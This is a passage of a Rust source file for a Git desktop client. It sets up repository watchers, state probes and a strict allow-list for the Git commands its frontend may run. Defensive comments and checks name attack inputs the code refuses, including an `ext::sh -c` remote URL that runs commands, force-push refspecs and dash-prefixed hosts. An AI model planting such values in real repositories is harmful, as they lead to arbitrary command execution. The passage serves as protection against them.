    repository_id: String,
    kind: &'static str,
    worktree_root: Option<String>,
}

/// Resolves each worktree's real, absolute gitdir via `rev-parse
/// --absolute-git-dir` (needed so a `Head`/`OperationState` event, which
/// `start_git_watcher` reports by gitdir, can be translated back to the worktree
/// root TypeScript actually keys its `RepoEntry`s by). A worktree that fails to
/// resolve (e.g. it was removed externally between being tracked and this call)
/// is silently skipped, not fatal to the rest. Split out from `watch_repo` because
/// `run()` spawns a blocking `git` process and must run off the async runtime's
/// worker thread, exactly like every other git-invoking command in this file.
fn resolve_worktree_gitdirs(roots: Vec<(PathBuf, String)>) -> Vec<(PathBuf, String)> {
    roots
        .into_iter()
        .filter_map(|(root, repo_id)| {
            let output = run(&root, &["rev-parse", "--absolute-git-dir"]).ok()?;
            (output.code == 0).then(|| (PathBuf::from(output.stdout.trim()), repo_id))
        })
        .collect()
}

/// Starts (or restarts, if already watching) a narrow `.git`-ref watcher for one
/// repository, covering exactly the worktrees named by `worktree_repo_ids`. The
/// full logic behind the `git_watch_repo` command, taking `&Repos`/`&GitWatches`
/// directly and a plain event callback instead of `State`/`AppHandle::emit` --
/// mirrors how `exec_on` relates to `git_exec` (Module 2 Phase 5), so this can be
/// exercised by a real test with real repositories and no Tauri app needed.
async fn watch_repo(
    repos: &Repos,
    watches: &GitWatches,
    on_event: impl Fn(GitChangeEvent) + Send + Sync + 'static,
    repository_id: String,
    worktree_repo_ids: Vec<String>,
) -> Result<(), String> {
    let roots: Vec<(PathBuf, String)> = worktree_repo_ids
        .iter()
        .filter_map(|id| repo_of(repos, id).ok())
        .map(|repo| (repo.root.clone(), clean_path_str(&repo.root)))
        .collect();

    let gitdirs = tauri::async_runtime::spawn_blocking(move || resolve_worktree_gitdirs(roots))
        .await
        .map_err(|e| e.to_string())?;

    let common_dir = PathBuf::from(&repository_id);
    let worktree_gitdirs: Vec<PathBuf> = gitdirs.iter().map(|(dir, _)| dir.clone()).collect();
    let gitdir_to_root: HashMap<PathBuf, String> = gitdirs.into_iter().collect();

    let event_repository_id = repository_id.clone();
    let watcher = watcher::start_git_watcher(&common_dir, &worktree_gitdirs, move |kind| {
        let (kind_name, worktree_root): (&'static str, Option<String>) = match &kind {
            watcher::GitChangeKind::Head(dir) => ("head", gitdir_to_root.get(dir).cloned()),
            watcher::GitChangeKind::OperationState(dir) => {
                ("operation-state", gitdir_to_root.get(dir).cloned())
            }
            watcher::GitChangeKind::Refs => ("refs", None),
            watcher::GitChangeKind::Remotes => ("remotes", None),
            watcher::GitChangeKind::Stash => ("stash", None),
            // No worktree path: the set of worktrees changed, not one of them (GIT-12.1).
            watcher::GitChangeKind::Worktrees => ("worktrees", None),
        };
        on_event(GitChangeEvent {
            repository_id: event_repository_id.clone(),
            kind: kind_name,
            worktree_root,
        });
    })
    .map_err(|e| e.to_string())?;

    watches
        .0
        .lock()
        .map_err(|e| e.to_string())?
        .insert(repository_id, watcher);
    Ok(())
}

#[tauri::command]
pub async fn git_watch_repo(
    app: AppHandle,
    state: State<'_, Repos>,
    watches: State<'_, GitWatches>,
    repository_id: String,
    worktree_repo_ids: Vec<String>,
) -> Result<(), String> {
    let handle = app.clone();
    watch_repo(
        &state,
        &watches,
        move |event| {
            let _ = handle.emit("git-changed", event);
        },
        repository_id,
        worktree_repo_ids,
    )
    .await
}

/// Stops watching one repository -- dropping its `RecommendedWatcher` ends the
/// watch immediately. Called once the last worktree of a repository is closed;
/// closing one of several open worktrees instead calls `git_watch_repo` again
/// with the remaining, narrower worktree list.
#[tauri::command]
pub fn git_unwatch_repo(
    watches: State<'_, GitWatches>,
    repository_id: String,
) -> Result<(), String> {
    watches
        .0
        .lock()
        .map_err(|e| e.to_string())?
        .remove(&repository_id);
    Ok(())
}

/// The interrupted operation the repository is sitting in, or "" when it is idle.
fn git_dir_of(repo: &Repo) -> Result<PathBuf, String> {
    if let Some(dir) = repo.git_dir.get() {
        return Ok(dir.clone());
    }
    let output = run(&repo.root, &["rev-parse", "--absolute-git-dir"])?;
    if output.code != 0 {
        return Err(output.stderr.trim().to_string());
    }
    let dir = PathBuf::from(output.stdout.trim());
    let _ = repo.git_dir.set(dir.clone());
    Ok(dir)
}

fn repo_state(repo: &Repo) -> Result<String, String> {
    let dir = git_dir_of(repo)?;
    let has = |name: &str| dir.join(name).exists();
    // `git am` and `git rebase --apply` share the `rebase-apply` directory, and only the
    // `applying` file inside it tells them apart -- so `am` has to be checked FIRST. Reported as
    // "rebase", the banner offered "Abort Rebase", which runs `git rebase --abort` and fails:
    // there is no rebase to abort, and the interrupted `am` is left exactly where it was.
    Ok(if has("rebase-apply/applying") {
        "am"
    } else if has("rebase-merge") || has("rebase-apply") {
        "rebase"
    } else if has("MERGE_HEAD") {
        "merge"
    } else if has("CHERRY_PICK_HEAD") {
        "cherry-pick"
    } else if has("REVERT_HEAD") {
        "revert"
    } else if has("BISECT_LOG") {
        "bisect"
    } else if sequencer_running(&dir) {
        // Checked last, and only when no `CHERRY_PICK_HEAD`/`REVERT_HEAD` is present: that pair
        // covers a pick that is *stopped on a conflict*, which the two arms above already name
        // more precisely. What is left is the gap between picks of a range -- `cherry-pick A..B`
        // that stopped, with work still to do -- where the state used to read as idle and the
        // panel offered a normal commit, which would have committed on top of a half-applied
        // sequence.
        "sequencer"
    } else {
        ""
    }
    .to_string())
}

/// Whether a `sequencer/todo` still names work to do.
///
/// The file is left in place by a finished sequence as well as a stopped one, so its existence
/// alone says nothing; what matters is whether a non-comment, non-blank line remains. A line
/// starting with `#` is a comment, as in a rebase todo.
///
/// A read failure means "no sequence", not an error: this runs inside a cheap state probe the
/// panel calls on every refresh, and a transient failure to read one file should not make the
/// whole repository look broken.
fn sequencer_running(git_dir: &Path) -> bool {
    fs::read_to_string(git_dir.join("sequencer/todo")).is_ok_and(|todo| {
        todo.lines()
            .any(|line| !line.trim().is_empty() && !line.trim_start().starts_with('#'))
    })
}

/// Whether an open worktree's folder can still be used as one:
/// - `missing`: the folder no longer exists (deleted, moved, or its drive is gone);
/// - `invalid`: it exists but Git no longer treats it as this work tree (its `.git` was
///   removed, or a different repository now lives there);
/// - `ready`: otherwise.
///
/// Cheap by design (one directory check, and one `rev-parse` only when the folder exists), so
/// the UI can call it whenever a refresh fails to tell "Git said no" from "the folder is gone".
fn probe_worktree(root: &Path) -> &'static str {
    if !root.is_dir() {
        return "missing";
    }
    let same_root = |reported: &str| match (
        PathBuf::from(reported.trim()).canonicalize(),
        root.canonicalize(),
    ) {
        (Ok(a), Ok(b)) => a == b,
        _ => false,
    };
    match run(root, &["rev-parse", "--show-toplevel"]) {
        Ok(output) if output.code == 0 && same_root(&output.stdout) => "ready",
        _ => "invalid",
    }
}

#[tauri::command]
pub async fn git_probe_worktree(
    state: State<'_, Repos>,
    repo_id: String,
) -> Result<String, String> {
    let repo = repo_of(&state, &repo_id)?;
    tauri::async_runtime::spawn_blocking(move || probe_worktree(&repo.root).to_string())
        .await
        .map_err(|e| e.to_string())
}

#[tauri::command]
pub async fn git_repo_state(state: State<'_, Repos>, repo_id: String) -> Result<String, String> {
    let repo = repo_of(&state, &repo_id)?;
    tauri::async_runtime::spawn_blocking(move || repo_state(&repo))
        .await
        .map_err(|e| e.to_string())?
}

/// One flag a subcommand is allowed to receive before a literal `--`. `prefix` matches
/// e.g. `--porcelain=` against `--porcelain=v2`; `takes_value` means the *next* argv
/// token is this flag's opaque value (a commit message, a branch name...) and is never
/// itself checked -- exactly like Git's own option parser treats `-m <value>`.
struct FlagRule {
    name: &'static str,
    prefix: bool,
    takes_value: bool,
}
const fn flag(name: &'static str) -> FlagRule {
    FlagRule {
        name,
        prefix: false,
        takes_value: false,
    }
}
const fn value_flag(name: &'static str) -> FlagRule {
    FlagRule {
        name,
        prefix: false,
        takes_value: true,
    }
}
const fn prefix_flag(name: &'static str) -> FlagRule {
    FlagRule {
        name,
        prefix: true,
        takes_value: false,
    }
}

// One `const` array per subcommand: `const` initializers are fully evaluated at
// compile time regardless of Rust's (narrower) rvalue-static-promotion rules, so the
// helper functions above can be used freely here.
const STATUS: &[FlagRule] = &[
    prefix_flag("--porcelain="),
    flag("--branch"),
    flag("-z"),
    flag("-uall"),
    // GIT-8.3: the background form. `-uall` names every file inside an untracked folder, which
    // is what approaches the output cap on a large un-ignored tree; `-unormal` names the folder
    // once, and the panel only needs the contents when the user expands one.
    flag("-unormal"),
    flag("--untracked-files=no"),
];
// Deliberately not `--show-toplevel`, `--absolute-git-dir` or `--git-common-dir`. Yavin runs all
// three, but never from TypeScript: discovering a work tree's top level, a worktree's git dir and
// a repository's common dir is Rust's own bookkeeping, which calls `run` directly and is not
// validated by this list at all. Listing them granted a flag no builder sends
// (`argvParity.test.ts`).
//
// `--git-common-dir` left this list with GIT-12.1: the frontend used to ask for it and normalise
// the answer as text to identify a repository, and now reads `RepoInfo.repository_id`, which
// `discover_common_dir` has already canonicalised.
const REV_PARSE: &[FlagRule] = &[flag("--verify"), flag("--is-shallow-repository")];
const CAT_FILE: &[FlagRule] = &[flag("--filters")];
const DIFF: &[FlagRule] = &[
    // GIT-15.2: the context width every patch Yavin builds carries. An exact literal rather
    // than a prefix or value rule for -U, because Yavin produces exactly one width and the
    // allow-list should say so -- which also means `validate_shape` needs no numeric check for
    // it, and `"diff"` keeps falling through to `paths_inside`.
    //
    // Spelled without the rule-constructor names on purpose: `argvParity.test.ts` reads this
    // file with a regex that does not know comments from code, so naming one here would grant
    // it. That is the test earning its keep, not a reason to write the comment differently.
    //
    // Without it, a repository with `diff.context = 0` made Yavin produce a zero-context
    // patch, which `git apply` refuses without `--unidiff-zero` -- so staging a hunk failed
    // in a repository whose owner had set a preference about *reading* diffs.
    flag("-U3"),
    flag("--no-ext-diff"),
    flag("--no-textconv"),
    flag("--no-color"),
    flag("--cached"),
    flag("--name-only"),
    flag("-M"),
    prefix_flag("--diff-filter="),
];
const NONE: &[FlagRule] = &[];
// Deliberately no `--ours`/`--theirs` for conflict resolution, despite the obvious appeal:
// on a path with no merge stages Git does NOT refuse them, it silently restores the file from
// the index and exits 0 -- i.e. exactly the unrecoverable working-tree discard that the bare
// `restore -- <path>` shape is refused for below. Taking one side of a conflict is done
// instead by reading that side's blob (`cat-file blob :2:/:3:<path>`) and writing it through
// the app's own undoable apply path, like every other discard in this app.
// `--staged` unstages; `--worktree` discards unstaged changes in the named files, restoring
// them from the index byte for byte -- which is what Discard is, and the only way to get the
// committed bytes of a file whose encoding is not UTF-8 back onto disk (GIT-04).
const RESTORE: &[FlagRule] = &[flag("--staged"), flag("--worktree")];
const RM: &[FlagRule] = &[flag("--cached")];
// `-a` (stage every tracked change first), `--amend` (replace HEAD instead of adding a new
// commit) and `-s` (append a Signed-off-by trailer) are Git's own ordinary commit modes --
// none of them can rewrite anything other than the working commit itself.
const COMMIT: &[FlagRule] = &[value_flag("-m"), flag("-a"), flag("--amend"), flag("-s")];
// A soft reset only moves HEAD (and the branch it points to) back one commit, leaving the
// index and working tree untouched -- nothing is deleted, and `validate_shape` below pins the
// target to exactly `HEAD~1`, so this can only ever undo the single most recent commit.
const RESET: &[FlagRule] = &[flag("--soft")];
const SWITCH: &[FlagRule] = &[value_flag("-c")];
const PULL: &[FlagRule] = &[
    flag("--ff-only"),
    flag("--rebase"),
    flag("--no-autostash"),
    flag("--no-rebase"),
    flag("--no-edit"),
];
// `--delete` and `--tags` are added for "Delete Remote Branch/Tag…" and "Push Tags"; neither
// takes a refspec of its own (see `validate_shape`'s two-positional arm below), so the
// no-force-push guarantee this file's other comments describe is unaffected.
const PUSH: &[FlagRule] = &[flag("--set-upstream"), flag("--delete"), flag("--tags")];
const SHOW: &[FlagRule] = &[
    prefix_flag("--pretty="),
    flag("--numstat"),
    // NUL-terminated records so paths need no unquoting (see `parseCommitDetails`).
    flag("-z"),
    // Added for Repository.commitFileDiff() -- a single historical commit's diff for
    // one file, matching the exact flag set `diff()` already uses for a working-tree/
    // index comparison (Module 9). `-U3` is part of that set (GIT-15.2): a commit's file
    // diff feeds the same `parseFileDiffs`/`DiffEditor` pipeline, and the two producers
    // disagreeing about hunk boundaries is what the view would show.
    flag("-U3"),
    flag("--no-ext-diff"),
    flag("--no-textconv"),
    flag("--no-color"),
    flag("-M"),
];
const STASH: &[FlagRule] = &[
    flag("-u"),
    flag("--staged"),
    flag("-p"),
    flag("--no-color"),
    // EXT-33 E0.1: `stash show -p` with no external diff or textconv driver, as every other
    // patch Yavin shows -- the drivers `.gitattributes` names cannot be overridden by `-c`.
    flag("--no-ext-diff"),
    flag("--no-textconv"),
    value_flag("-m"),
];
const TAG: &[FlagRule] = &[flag("-l"), flag("-d")];
// The patch content itself travels over stdin, not argv -- see `git_exec`'s `input`.
const APPLY: &[FlagRule] = &[flag("--cached"), flag("-R")];
// WS9: `blame --porcelain -- <path>` for inline line annotations. Porcelain is the stable
// machine format (never colored, no textconv). No revision positional is permitted
// (`validate_shape` pins exactly one path after `--`), so blame only ever reads the working-tree
// file's own history -- a read, confined to the repository like every other path argument.
const BLAME: &[FlagRule] = &[flag("--porcelain")];
// WS10: `ls-files -u -z -- <path>` lists the unmerged index stages for a path, so a merge-conflict
// resolution can be *verified* (no stages left) after it stages the file. A read, confined to a
// path like every other; `validate_shape` allows the whole index or one path.
const LS_FILES: &[FlagRule] = &[flag("-s"), flag("-u"), flag("-z")];
// The branch name being validated is the whole point of this call, so it must pass
// through untouched (even if it starts with '-') for Git's own check to accept/reject.
const CHECK_REF_FORMAT: &[FlagRule] = &[value_flag("--branch")];
const SYMBOLIC_REF: &[FlagRule] = &[flag("--short")];
// Abandoning one commit of a sequence and carrying on, for the three subcommands that have a
// sequence. `merge` has none for `--skip` to advance past, and `Repository.skip()` refuses to
// ask it of one, so merge has a list of its own rather than a flag Git would reject with a
// generic argument error.
const ABORT_CONTINUE: &[FlagRule] = &[flag("--abort"), flag("--continue"), flag("--skip")];
const MERGE: &[FlagRule] = &[flag("--abort"), flag("--continue")];
// Finishing or abandoning an interrupted `git am` (GIT-12.2). Deliberately only the three
// resolution flags and no positional: `am <mbox>` would *start* applying a mailbox the renderer
// named, which is a write of arbitrary commits, not the resolution of one already in progress.
const AM: &[FlagRule] = &[flag("--abort"), flag("--continue"), flag("--skip")];
// `--all` (every ref, for the graph's "All" scope) and a single trailing branch name
// (its "pick a branch" scope) are the only two ways `graphLog`'s ref scope can widen
// past the implicit HEAD-only default; `validate_shape` pins the exact shape.
const LOG: &[FlagRule] = &[
    value_flag("-n"),
    flag("--topo-order"),
    flag("--all"),
    prefix_flag("--pretty="),
    prefix_flag("--date="),
    // Full ref names in `%D`, so the graph can tell a local branch containing a slash from a
    // remote-tracking one. Purely a display format; it reaches nothing new.
    prefix_flag("--decorate="),
];
const FOR_EACH_REF: &[FlagRule] = &[prefix_flag("--format=")];
// Like `stash` (`push`/`pop`/`apply`/`drop`/`list` are positional, not flags, so this
// allow-list only governs `--porcelain`), TypeScript currently only ever calls
// `worktree list --porcelain`; nothing constructs `worktree add/remove/lock/prune`
// yet, so there is nothing else to validate here today.
const WORKTREE: &[FlagRule] = &[flag("--porcelain"), flag("-z")];
// Deletion and rename -- no create flag, since `switch -c` already owns creation
// (SWITCH above). `-d`/`-D` are Git's own two-tier safety (safe delete vs. force);
// neither can bypass Git's separate, unconditional refusal to delete a branch
// checked out in any worktree (verified empirically, not assumed). `-m` (rename) is
// a pure local metadata change -- it moves a ref name, never a commit -- and has no
// refspec/force-push equivalent, so it doesn't reopen anything the delete-only
// design above was guarding against.
const BRANCH: &[FlagRule] = &[flag("-d"), flag("-D"), flag("-m")];
// `--prune` only ever removes LOCAL records of refs the remote no longer has -- it
// can never delete anything from the remote itself, and it never resets the graph
// (it removes a ref, never a commit object; see the plan's Section T). `--all`
// (Fetch From All Remotes) fetches every configured remote instead of just the
// current branch's; it takes no remote/refspec positional of its own.
const FETCH: &[FlagRule] = &[flag("--prune"), flag("--all")];

/// The declarative allow-list this whole design leans on: every subcommand
/// TypeScript may run, and every flag it may pass before a literal `--`. Anything not
/// listed here -- including a whole subcommand -- is refused. This is the single place
/// that needs updating when TypeScript needs a new Git capability.
fn rules_for(subcommand: &str) -> Option<&'static [FlagRule]> {
    Some(match subcommand {
        "status" => STATUS,
        "rev-parse" => REV_PARSE,
        "cat-file" => CAT_FILE,
        "diff" => DIFF,
        "blame" => BLAME,
        "ls-files" => LS_FILES,
        // `hash-object` names the bytes currently in the working tree, which is how a hunk
        // action decides whether the diff it came from is still the current one (GIT-12.4).
        // **NONE, so no flag at all**: the `-w` form writes an object into the database and
        // `--stdin` reads content from the caller instead of the named file, and neither is a
        // read of one file. Without them it only prints an id.
        "hash-object" => NONE,
        "add" => NONE,
        "restore" => RESTORE,
        "rm" => RM,
        "commit" => COMMIT,
        "reset" => RESET,
        "switch" => SWITCH,
        "branch" => BRANCH,
        "remote" => NONE,
        "fetch" => FETCH,
        "pull" => PULL,
        "push" => PUSH,
        "show" => SHOW,
        "stash" => STASH,
        "tag" => TAG,
        "apply" => APPLY,
        "check-ref-format" => CHECK_REF_FORMAT,
        "symbolic-ref" => SYMBOLIC_REF,
        "rebase" => ABORT_CONTINUE,
        "am" => AM,
        // `bisect` takes NONE, with `validate_shape` pinning it to exactly `["reset"]`: `reset`
        // is the only bisect verb the panel offers. `start`, `good`, `bad` and `run` drive a
        // search -- `run` executes an arbitrary command -- and none of them is "get out of this
        // state", which is all the banner needs.
        "bisect" => NONE,
        "merge" => MERGE,
        "cherry-pick" => ABORT_CONTINUE,
        "revert" => ABORT_CONTINUE,
        "log" => LOG,
        "for-each-ref" => FOR_EACH_REF,
        "worktree" => WORKTREE,
        _ => return None,
    })
}

/// Whether an (allowed) Git argv writes files in the working tree -- the commands whose
/// results the watcher then sees, and which are therefore registered as a Yavin operation.
///
/// Deliberately not every command that is not a read. `add` and `commit` change the index, not
/// the working tree; an operation for them would make an external edit that `add` then staged
/// look exactly like a checkout Git wrote, and be credited to Yavin.
pub(crate) fn writes_worktree(args: &[String]) -> bool {
    let Some((subcommand, rest)) = args.split_first() else {
        return false;
    };
    let has = |flag: &str| rest.iter().any(|arg| arg == flag);
    match subcommand.as_str() {
        "switch" | "pull" | "merge" | "rebase" | "cherry-pick" | "revert" => true,
        // Bare `git stash` is `git stash push`.
        "stash" => matches!(
            rest.first().map(String::as_str),
            None | Some("push" | "pop" | "apply")
        ),
        "restore" => has("--worktree") || has("-W"),
        "rm" | "apply" => !has("--cached"),
        "reset" => has("--hard") || has("--merge") || has("--keep"),
        _ => false,
    }
}

fn validate_args(subcommand: &str, rest: &[String]) -> Result<(), String> {
    let rules = rules_for(subcommand)
        .ok_or_else(|| format!("Git operation '{subcommand}' is not supported"))?;
    let mut i = 0;
    let mut positional_only = false;
    // Everything that is not a flag (or a flag's value), and every flag that matched a rule.
    // `validate_shape` needs both: which flags are present, and what the positionals are.
    let mut positionals: Vec<&str> = Vec::new();
    let mut flags: Vec<&str> = Vec::new();
    while i < rest.len() {
        let arg = rest[i].as_str();
        if positional_only {
            positionals.push(arg);
            i += 1;
            continue;
        }
        if arg == "--" {
            positional_only = true;
            i += 1;
            continue;
        }
        if !arg.starts_with('-') {
            positionals.push(arg);
            i += 1;
            continue;
        }
        let rule = rules.iter().find(|r| {
            if r.prefix {
                arg.starts_with(r.name)
            } else {
                arg == r.name
            }
        });
        match rule {
            None => {
                return Err(format!(
                    "Argument '{arg}' is not permitted for 'git {subcommand}'"
                ))
            }
            Some(r) => {
                flags.push(arg);
                i += 1;
                if r.takes_value {
                    // The next token is this flag's value, whatever it looks like --
                    // it can never be reinterpreted as an option of its own.
                    i += 1;
                }
            }
        }
    }
    validate_shape(subcommand, &flags, &positionals)
}

/// A refspec is `[+]<src>:<dst>` (`+` forces the update, an empty `<src>` deletes the
/// remote ref). Yavin never passes one, and each of those forms would defeat a guarantee the
/// flag allow-list otherwise gives: there is no `--force` or `--delete` flag, yet `push origin
/// +main:main` and `push origin :branch` are both a positional away. Also rejects `::`
/// (`ext::` remote helpers) and anything URL-shaped, since only configured remote *names* are
/// ever used.
fn looks_like_refspec_or_url(arg: &str) -> bool {
    arg.starts_with('+') || arg.contains(':') || arg.contains("://")
}

/// Whether a positional is a path inside the repository, decided lexically before Git starts.
///
/// Every path this app passes to Git is relative to the work tree's top level
/// (`relativeToRoot`), and that is what the allow-list should accept: an absolute path, a
/// drive letter, a UNC or extended-length prefix, a `..` component and any pathspec magic
/// (`:(icase)`, `:!`) are refused, so what a path outside the work tree would mean to Git is
/// never something this boundary has to reason about. `.` -- the whole work tree, which
/// `status` asks for -- is a path inside it.
fn is_path_inside(arg: &str) -> bool {
    use std::path::Component;
    if arg.is_empty() || arg.chars().any(char::is_control) {
        return false;
    }
    // Rooted (`/x`), a UNC or extended-length prefix (`\\server\share`, `\\?\C:\x`), or a
    // drive-relative path (`\x`).
    if arg.starts_with('/') || arg.starts_with('\\') {
        return false;
    }
    // A drive letter (`C:/x`), a pathspec magic prefix, or an index spec -- a path Yavin
    // passes never holds a colon, on Windows least of all.
    if arg.contains(':') {
        return false;
    }
    !Path::new(arg)
        .components()
        .any(|part| !matches!(part, Component::Normal(_) | Component::CurDir))
}

/// Refuses the whole operation unless every positional is a path inside the repository.
fn paths_inside(subcommand: &str, positionals: &[&str]) -> Result<(), String> {
    match positionals.iter().find(|arg| !is_path_inside(arg)) {
        None => Ok(()),
        Some(outside) => Err(format!(
            "'git {subcommand}' takes paths inside the repository; '{outside}' is not one"
        )),
    }
}

/// Whether a positional names a remote the repository has configured. Git also takes a place
/// to fetch from or push to here -- a path on this machine, a share, a URL -- and the app only
/// ever names a remote, so only a name is accepted: no separator, no colon, and no leading
/// dash or dot.
fn is_remote_name(arg: &str) -> bool {
    !arg.is_empty()
        && !arg.starts_with('-')
        && !arg.starts_with('.')
        && arg
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
}

/// A bare object name: lowercase hex, long enough to be unambiguous in practice. Used where
/// the app means "this one commit" and a revision *expression* (`HEAD~3`, `a..b`, `main^`)
/// would silently mean something much broader.
/// How many commits `git log` may be asked to walk from at once (GIT-9).
///
/// The graph names the scope's tips so its pages are a window into one walk. A repository with
/// thousands of remote-tracking refs would make an argument list the operating system refuses,
/// so past this the window falls back to walking the refs symbolically, as it did before. The
/// window's own cap is the same number.
const MAX_LOG_TIPS: usize = 256;

fn is_commit_hash(arg: &str) -> bool {
    arg.len() >= 7 && arg.len() <= 64 && arg.chars().all(|c| c.is_ascii_hexdigit())
}

/// Whether a URL may be stored as a remote's address.
///
/// This is a security boundary, not a tidiness check. `git remote add` writes the URL into
/// `.git/config`, and any later `fetch`/`pull`/`push` hands it to Git's transport layer --
/// where the `<helper>::<address>` form *executes* `git-remote-<helper>`, so a URL of
/// `ext::sh -c '<anything>'` is arbitrary command execution the moment the next fetch runs.
/// Everywhere else a URL could be smuggled in, `looks_like_refspec_or_url` already refuses it;
/// `remote add` is the one place a URL is legitimately the point, so it needs a positive
/// allow-list of the transports Git itself documents as URLs instead.
///
/// Reachable from the free-text "Add Remote…" dialog and from the AI tool surface, whose input
/// can be influenced by repository content -- so it is reachable by an attacker who only gets
/// the user to open a repository.
fn is_safe_remote_url(url: &str) -> bool {
    // `::` is the remote-helper form. A control character can also terminate the line in
    // `.git/config` and forge a second, unrelated setting underneath it.
    if url.is_empty()
        || url.contains("::")
        || url.starts_with('-')
        || url.chars().any(char::is_control)
    {
        return false;
    }
    // A host beginning with `-` is read as an option by the `ssh` that Git invokes on the
    // app's behalf -- the CVE-2017-1000117 class -- so it is refused wherever a host appears.
    let host_is_safe = |host: &str| !host.is_empty() && !host.starts_with('-');

    // `file://` names no host at all in its usual `file:///srv/git/r.git` form, so it is
    // checked on its path instead of being held to the host rule below.
    if let Some(path) = url.strip_prefix("file://") {
        return !path.is_empty();
    }
    for scheme in ["https://", "http://", "ssh://", "git://"] {
        if let Some(rest) = url.strip_prefix(scheme) {
            let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
            // Strip `user[:password]@`, legitimate on https:// and ssh://.
            let host = authority.rsplit('@').next().unwrap_or("");
            let host = host.split(':').next().unwrap_or("");
            return host_is_safe(host);
        }
    }
    // Any other `scheme://` is a transport this app has no reason to store.
    if url.contains("://") {
        return false;
    }
    // Git's scp-like SSH shorthand, `[user@]host:path`.
    if let Some((authority, _path)) = url.split_once(':') {
        return host_is_safe(authority.rsplit('@').next().unwrap_or(""));
    }
    // A plain local path (a sibling clone, a mounted share). Names no program to run.
    true
}

/// The exact argument shapes Yavin's own `Repository` methods produce, for the subcommands
/// where a permitted flag set alone leaves something dangerous reachable through positionals
/// (see the table test `every_repository_argv_shape_still_validates`). Subcommands not listed
/// here take ordinary pathspecs/revisions/names and are governed by their flag rules alone.
fn validate_shape(subcommand: &str, flags: &[&str], positionals: &[&str]) -> Result<(), String> {
    let refuse = |why: &str| {
        Err(format!(
            "'git {subcommand}' with these arguments is not permitted: {why}"
        ))
    };
    match subcommand {
        // fetch only ever runs against the branch's configured remote(s) (plain, or every
        // remote with --all); "Pull from…" is the one place a plain remote+branch pair is
        // legitimate on the read/network side, same reasoning as push-to below.
        "fetch" if !positionals.is_empty() => refuse("it takes no remote or refspec arguments"),
        "pull" => match positionals {
            [] => Ok(()),
            [remote, branch]
                if is_remote_name(remote) && !looks_like_refspec_or_url(branch) =>
            {
                Ok(())
            }
            _ => refuse(
                "only a plain pull, or pull <remote> <branch> naming a configured remote, \
                 is allowed",
            ),
        },
        // push: bare (optionally --tags), --set-upstream <remote> <branch> (publish),
        // --delete <remote> <ref> (Delete Remote Branch/Tag), or a plain <remote> <branch>
        // (Push to…) -- never a refspec, a URL or an `ext::` transport (`looks_like_refspec_or_url`).
        "push" => match positionals {
            [] => Ok(()),
            [remote, branch]
                if flags.contains(&"--set-upstream")
                    && is_remote_name(remote)
                    && !looks_like_refspec_or_url(branch) =>
            {
                Ok(())
            }
            [remote, ref_name]
                if flags.contains(&"--delete")
                    && is_remote_name(remote)
                    && !looks_like_refspec_or_url(ref_name) =>
            {
                Ok(())
            }
            [remote, branch]
                if flags.is_empty()
                    && is_remote_name(remote)
                    && !looks_like_refspec_or_url(branch) =>
            {
                Ok(())
            }
            _ => refuse(
                "only a plain push, push --tags, --set-upstream <remote> <branch>, \
                 --delete <remote> <ref>, or push <remote> <branch> is allowed",
            ),
        },
        // Bare `git remote` lists names; `add`/`remove` take exactly the two/one positional(s)
        // Repository.addRemote()/removeRemote() produce. Re-pointing a remote's URL
        // (`set-url`) or renaming one is not something the app does.
        "remote" => match positionals {
            [] => Ok(()),
            ["add", name, url] if !name.is_empty() && !name.chars().any(char::is_control) => {
                if is_safe_remote_url(url) {
                    Ok(())
                } else {
                    refuse(
                        "that remote URL is not an accepted transport -- a remote helper such \
                         as `ext::` runs an arbitrary program on the next fetch",
                    )
                }
            }
            ["remove", name] if !name.is_empty() => Ok(()),
            // Reads the URL back for the commit hover card's "Open on GitHub" link.
            ["get-url", name] if !name.is_empty() => Ok(()),
            _ => refuse("only listing, adding, removing or reading the URL of a remote is allowed"),
        },
        "worktree" if positionals != ["list"] => refuse("only `worktree list` is allowed"),
        // `-a`/`--amend`/`-s` never replace the need for an explicit message -- without `-m`
        // a bare `commit --amend` would try to open an interactive editor Yavin never wires up.
        "commit" if !flags.contains(&"-m") || !positionals.is_empty() => {
            refuse("a commit message (-m) is required, and commit takes no positionals")
        }
        // A soft reset that isn't pinned to exactly one commit back would let a caller move
        // HEAD arbitrarily far; `Repository.undoLastCommit()` never asks for more than this.
        "reset" if flags != ["--soft"] || positionals != ["HEAD~1"] => {
            refuse("only a soft reset of HEAD~1 (undoing the last commit) is allowed")
        }
        "tag" => match (flags, positionals) {
            (["-l"], []) => Ok(()),
            ([], [name]) if !name.is_empty() => Ok(()),
            (["-d"], [name]) if !name.is_empty() => Ok(()),
            _ => refuse("only listing, creating or deleting a local tag is allowed"),
        },
        "branch" => match (flags, positionals) {
            (["-d"], [name]) | (["-D"], [name]) if !name.is_empty() => Ok(()),
            (["-m"], [new_name]) if !new_name.is_empty() => Ok(()),
            (["-m"], [old_name, new_name]) if !old_name.is_empty() && !new_name.is_empty() => {
                Ok(())
            }
            _ => refuse("only deleting (-d/-D) or renaming (-m) a branch is allowed"),
        },
        // "clear" (Drop All Stashes) and "show" (View Stash, read-only) join the existing
        // verbs; `-p`/`--no-color` on `show` are the same flags `diff()`/`show()` already use
        // for a readable, unambiguous unified diff.
        "stash" => match positionals {
            ["push" | "list" | "clear"] => Ok(()),
            ["pop" | "apply" | "drop"] => Ok(()),
            ["pop" | "apply" | "drop" | "show", entry] if is_stash_ref(entry) => Ok(()),
            _ => {
                refuse("only push, list, clear, show, pop, apply and drop of a stash@{n} entry are allowed")
            }
        },

        // WS9: blame reads exactly one file's working-tree history. Pinning it to a single path
        // positional forbids a revision/range positional (`blame <rev> -- <path>`, `blame a..b`),
        // so it can never be steered to blame arbitrary history the UI never asks for.
        "blame" => match positionals {
            [path] if is_path_inside(path) => Ok(()),
            _ => refuse("blame takes exactly one file path inside the repository, after --"),
        },
        // WS10: ls-files is a read; it lists the whole index or exactly one path's unmerged stages.
        "ls-files" => match positionals {
            [] => Ok(()),
            [path] if is_path_inside(path) => Ok(()),
            _ => refuse("ls-files takes at most one file path inside the repository, after --"),
        },
        // GIT-12.4: exactly one path inside the repository, and never "everything" -- hashing the
        // whole tree is not what this is for, and a path outside it would read a file the
        // workspace does not cover. The flag list above refuses `-w` and `--stdin` separately,
        // which is what keeps this a read.
        "hash-object" => match positionals {
            [path] if is_path_inside(path) => Ok(()),
            _ => refuse("hash-object takes exactly one file path inside the repository, after --"),
        },
        // Every positional of these is a path, and each one has to be inside the repository.
